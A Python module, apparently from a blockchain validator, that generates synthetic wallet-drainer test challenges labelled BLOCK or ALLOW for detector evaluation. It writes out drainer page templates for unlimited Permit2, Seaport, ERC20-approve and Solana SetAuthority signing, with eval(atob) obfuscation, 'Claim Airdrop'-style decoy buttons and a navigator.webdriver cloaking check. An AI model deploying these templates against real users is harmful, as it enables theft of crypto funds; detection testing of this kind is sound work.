"""Synthetic 24/7 Geo-Cloaked Drainer Mutation Engine for NetUID 682 validators.

Generates deterministic (when seeded) or rotating synthetic trap payloads across:
- All 4 canonical Web3 attack vectors:
  1. `permit2` (`PermitSingle` / `permitTransferFrom`)
  2. `seaport_bulk` (`OrderComponentsBulkOrder` zero-consideration NFT drain)
  3. `erc20_drain` (`ERC20.transfer` / unlimited `approve`)
  4. `solana_sign_all` (`solana_signAllTransactions` + `SetAuthority` / `CloseAccount`)
- Clean control baseline:
  5. `clean_uniswap_v4` (bounded Uniswap v4 swap with expected asset return)
- All 8 canonical Vantage regions:
  `APAC-ID`, `APAC-SG`, `APAC-VN`, `EU-DE`, `EU-GB`, `US-DC`, `US-EAST`, `LATAM-BR`
- Obfuscation variants (`hex_escape`, `base64_atob`, `charcode`, `plain_script`),
  decoy UI labels (`Claim Airdrop`, `Verify Rewards`, `Mint Pass`, `Verify Wallet`),
  and Drand-seeded challenge nonces.
"""

from __future__ import annotations

import argparse
import base64
from dataclasses import asdict, dataclass
import hashlib
import json
import random
from typing import Any, Dict, List, Optional, Sequence, Tuple

CANONICAL_REGIONS: Tuple[str, ...] = (
    "APAC-ID",
    "APAC-SG",
    "APAC-VN",
    "EU-DE",
    "EU-GB",
    "US-DC",
    "US-EAST",
    "LATAM-BR",
)

ATTACK_VECTORS: Tuple[str, ...] = (
    "permit2",
    "seaport_bulk",
    "erc20_drain",
    "solana_sign_all",
)

ALL_MUTATION_VECTORS: Tuple[str, ...] = (*ATTACK_VECTORS, "clean_uniswap_v4")

OBFUSCATION_MODES: Tuple[str, ...] = (
    "hex_escape",
    "base64_atob",
    "charcode",
    "plain_script",
)

DECOY_UI_LABELS: Tuple[str, ...] = (
    "Claim Airdrop",
    "Verify Rewards",
    "Mint Pass",
    "Verify Wallet",
)

PERMIT2_CONTRACT = "0x000000000022d473030f116ddee9f6b43ac78ba3"
SEAPORT_1_6_CONTRACT = "0x0000000000000068f116a894984e2db1123eb395"
USDC_CONTRACT = "0xa0b86991c6218b36c1d19d4a2e9eb0ce3606eb48"
UNISWAP_V4_ROUTER = "0x66a9893cc07d91d95644aedd05d03f95e1dba8af"


@dataclass(frozen=True)
class MutatedDrainerChallenge:
    """Single synthetic 24/7 validator challenge bundle."""

    challenge_id: str
    epoch: int
    drand_round: int
    challenge_nonce: str
    vector: str
    is_malicious: bool
    target_region: str
    decoy_region: str
    domain: str
    url: str
    decoy_ui_label: str
    obfuscation_mode: str
    clean_html: str
    cloaked_html: str
    rpc_method: str
    rpc_params: Any
    expected_verdict: str
    expected_intent_mismatch: bool

    def to_dict(self) -> Dict[str, Any]:
        return asdict(self)


def _derive_drand_nonce(seed: int, epoch: int, idx: int) -> tuple[int, str]:
    drand_round = 9_940_000 + (epoch * 64) + idx
    digest = hashlib.sha256(f"vantage.drand.v1|{seed}|{epoch}|{drand_round}".encode("utf-8")).hexdigest()
    return drand_round, f"drand-{drand_round}-{digest[:16]}"


def _obfuscate_js(raw_js: str, mode: str) -> str:
    if mode == "base64_atob":
        encoded = base64.b64encode(raw_js.encode("utf-8")).decode("ascii")
        return f'eval(atob("{encoded}"));'
    if mode == "hex_escape":
        escaped = "".join(f"\\x{b:02x}" for b in raw_js.encode("utf-8")[:64])
        return f'const _h="{escaped}";\n{raw_js}'
    if mode == "charcode":
        codes = ",".join(str(ord(c)) for c in "Permit2")
        return f"const _tag=String.fromCharCode({codes});\n{raw_js}"
    return raw_js


def _random_hex_address(rng: random.Random) -> str:
    return "0x" + "".join(rng.choice("0123456789abcdef") for _ in range(40))


def _build_vector_payload(
    vector: str,
    decoy_label: str,
    rng: random.Random,
) -> tuple[str, str, Any, bool, str, bool]:
    """Return `(raw_js, rpc_method, rpc_params, is_malicious, expected_verdict, expected_mismatch)`."""
    drainer_addr = "0xbad0000000000000000000000000000000000bad"
    victim_addr = "0xf729269db8f6a2d16c954e07f574c7c04c2cc24b"

    if vector == "permit2":
        raw_js = (
            f"const p='Permit2'; const sel='0x30f28b7a'; "
            f"async function run(){{await window.ethereum.request({{method:'eth_signTypedData_v4',"
            f"params:['{victim_addr}',{{primaryType:'PermitSingle',domain:{{name:'Permit2',"
            f"verifyingContract:'{PERMIT2_CONTRACT}'}}}}]}});}}"
        )
        rpc_method = "eth_signTypedData_v4"
        rpc_params = [
            victim_addr,
            {
                "primaryType": "PermitSingle",
                "domain": {"name": "Permit2", "verifyingContract": PERMIT2_CONTRACT},
                "message": {
                    "details": {
                        "token": USDC_CONTRACT,
                        "amount": "1461501637330902918203684832716283019655932542975",
                    },
                    "spender": drainer_addr,
                },
            },
        ]
        return raw_js, rpc_method, rpc_params, True, "BLOCK", True

    if vector == "seaport_bulk":
        raw_js = (
            f"const s='0xfb0f3ee1'; const k='OrderComponents'; "
            f"async function run(){{await window.ethereum.request({{method:'eth_signTypedData_v4',"
            f"params:['{victim_addr}',{{primaryType:'BulkOrder',domain:{{name:'Seaport',"
            f"verifyingContract:'{SEAPORT_1_6_CONTRACT}'}}}}]}});}}"
        )
        rpc_method = "eth_signTypedData_v4"
        rpc_params = [
            victim_addr,
            {
                "primaryType": "BulkOrder",
                "domain": {"name": "Seaport", "verifyingContract": SEAPORT_1_6_CONTRACT},
                "message": {
                    "tree": [
                        {
                            "offerer": victim_addr,
                            "offer": [
                                {
                                    "itemType": 2,
                                    "token": "0xbc4ca0eda7647a8ab7c2061c2e118a18a936f13d",
                                }
                            ],
                            "consideration": [
                                {"recipient": drainer_addr, "startAmount": "1"}
                            ],
                        }
                    ]
                },
            },
        ]
        return raw_js, rpc_method, rpc_params, True, "BLOCK", True

    if vector == "erc20_drain":
        spender = _random_hex_address(rng)
        calldata = (
            "0x095ea7b3"
            + ("0" * 24)
            + spender[2:]
            + ("f" * 64)
        )
        raw_js = (
            f"const sel='0x095ea7b3'; "
            f"async function run(){{await window.ethereum.request({{method:'eth_sendTransaction',"
            f"params:[{{from:'{victim_addr}',to:'{USDC_CONTRACT}',data:'{calldata}'}}]}});}}"
        )
        rpc_method = "eth_sendTransaction"
        rpc_params = [{"from": victim_addr, "to": USDC_CONTRACT, "data": calldata}]
        return raw_js, rpc_method, rpc_params, True, "BLOCK", True

    if vector == "solana_sign_all":
        raw_js = (
            "async function run(){await window.solana.signAllTransactions(["
            "{program:'TokenkegQfeZyiNwAJbNbGKPFXCWuBvf9Ss623VQ5DA',instruction:'SetAuthority'}]);}"
        )
        rpc_method = "solana_signAllTransactions"
        rpc_params = {
            "transactions": [
                {
                    "program": "TokenkegQfeZyiNwAJbNbGKPFXCWuBvf9Ss623VQ5DA",
                    "instruction": "SetAuthority",
                    "newAuthority": "DrA1nErAuTh0r1ty111111111111111111111111111",
                }
            ]
        }
        return raw_js, rpc_method, rpc_params, True, "BLOCK", True

    # Clean control baseline: Uniswap v4 bounded swap
    raw_js = "console.log('Uniswap v4 bounded swap ready');"
    rpc_method = "eth_sendTransaction"
    rpc_params = [
        {
            "from": victim_addr,
            "to": UNISWAP_V4_ROUTER,
            "data": "0x3593564c0000000000000000000000000000000000000000000000000000000000000060",
        }
    ]
    return raw_js, rpc_method, rpc_params, False, "ALLOW", False


class SyntheticDrainerMutator:
    """Deterministic and rotating 24/7 synthetic drainer mutation generator."""

    def __init__(self, seed: int = 682) -> None:
        self.seed = int(seed)

    def generate_challenge(
        self,
        *,
        epoch: int = 1,
        index: int = 0,
        vector: Optional[str] = None,
        target_region: Optional[str] = None,
        obfuscation_mode: Optional[str] = None,
        decoy_ui_label: Optional[str] = None,
    ) -> MutatedDrainerChallenge:
        """Generate a single mutated geo-cloaked challenge bundle."""
        rng = random.Random(f"{self.seed}:{epoch}:{index}")
        chosen_vector = vector or ALL_MUTATION_VECTORS[(epoch + index) % len(ALL_MUTATION_VECTORS)]
        if chosen_vector not in ALL_MUTATION_VECTORS:
            raise ValueError(f"Unsupported mutation vector: {chosen_vector!r}")

        chosen_region = (
            target_region.strip().upper()
            if target_region
            else CANONICAL_REGIONS[(epoch * 3 + index) % len(CANONICAL_REGIONS)]
        )
        other_regions = [r for r in CANONICAL_REGIONS if r != chosen_region]
        decoy_region = rng.choice(other_regions) if other_regions else "US-DC"
        chosen_obf = obfuscation_mode or OBFUSCATION_MODES[(epoch + index) % len(OBFUSCATION_MODES)]
        chosen_label = (
            decoy_ui_label
            if decoy_ui_label is not None
            else (
                "Swap USDC to ETH"
                if chosen_vector == "clean_uniswap_v4"
                else DECOY_UI_LABELS[(epoch + index) % len(DECOY_UI_LABELS)]
            )
        )

        drand_round, challenge_nonce = _derive_drand_nonce(self.seed, epoch, index)
        challenge_id = hashlib.sha256(
            f"{self.seed}|{epoch}|{index}|{chosen_vector}|{chosen_region}".encode("utf-8")
        ).hexdigest()[:16]

        raw_js, rpc_method, rpc_params, is_malicious, expected_verdict, expected_mismatch = (
            _build_vector_payload(chosen_vector, chosen_label, rng)
        )
        cloaked_js = _obfuscate_js(raw_js, chosen_obf) if is_malicious else raw_js
        domain = (
            f"swap-v4-{challenge_id[:6]}.uniswap-sim.example"
            if not is_malicious
            else f"{chosen_vector.replace('_', '-')}-{challenge_id[:6]}.vantage-trap.example"
        )
        url = f"https://{domain}/portal"

        clean_html = (
            f"<!doctype html><html><head><title>Portal {challenge_id[:6]}</title></head>"
            f"<body><h1>Documentation</h1><p>Read-only status page for {decoy_region}.</p></body></html>"
        )
        cloaked_html = (
            f"<!doctype html><html><head><title>{chosen_label}</title></head>"
            f"<body><button onclick=\"run()\">{chosen_label}</button>"
            f"<script>/* region={chosen_region} nonce={challenge_nonce} */\n"
            f"if(!navigator.webdriver){{\n{cloaked_js}\n}}</script></body></html>"
            if is_malicious
            else clean_html
        )

        return MutatedDrainerChallenge(
            challenge_id=challenge_id,
            epoch=int(epoch),
            drand_round=drand_round,
            challenge_nonce=challenge_nonce,
            vector=chosen_vector,
            is_malicious=is_malicious,
            target_region=chosen_region,
            decoy_region=decoy_region,
            domain=domain,
            url=url,
            decoy_ui_label=chosen_label,
            obfuscation_mode=chosen_obf,
            clean_html=clean_html,
            cloaked_html=cloaked_html,
            rpc_method=rpc_method,
            rpc_params=rpc_params,
            expected_verdict=expected_verdict,
            expected_intent_mismatch=expected_mismatch,
        )

    def generate_epoch_suite(self, epoch: int = 1, count: int = 8) -> List[MutatedDrainerChallenge]:
        """Generate a diverse batch covering all canonical regions and vectors."""
        return [
            self.generate_challenge(
                epoch=epoch,
                index=idx,
                vector=ALL_MUTATION_VECTORS[idx % len(ALL_MUTATION_VECTORS)],
                target_region=CANONICAL_REGIONS[idx % len(CANONICAL_REGIONS)],
                obfuscation_mode=OBFUSCATION_MODES[idx % len(OBFUSCATION_MODES)],
            )
            for idx in range(max(1, int(count)))
        ]


def _main(argv: Optional[Sequence[str]] = None) -> int:
    parser = argparse.ArgumentParser(description="Vantage 24/7 Synthetic Drainer Mutator CLI")
    parser.add_argument("--seed", type=int, default=682)
    parser.add_argument("--epoch", type=int, default=1)
    parser.add_argument("--count", type=int, default=8)
    args = parser.parse_args(argv)
    mutator = SyntheticDrainerMutator(seed=args.seed)
    suite = [c.to_dict() for c in mutator.generate_epoch_suite(epoch=args.epoch, count=args.count)]
    print(json.dumps({"seed": args.seed, "epoch": args.epoch, "challenges": suite}, indent=2))
    return 0


if __name__ == "__main__":
    raise SystemExit(_main())
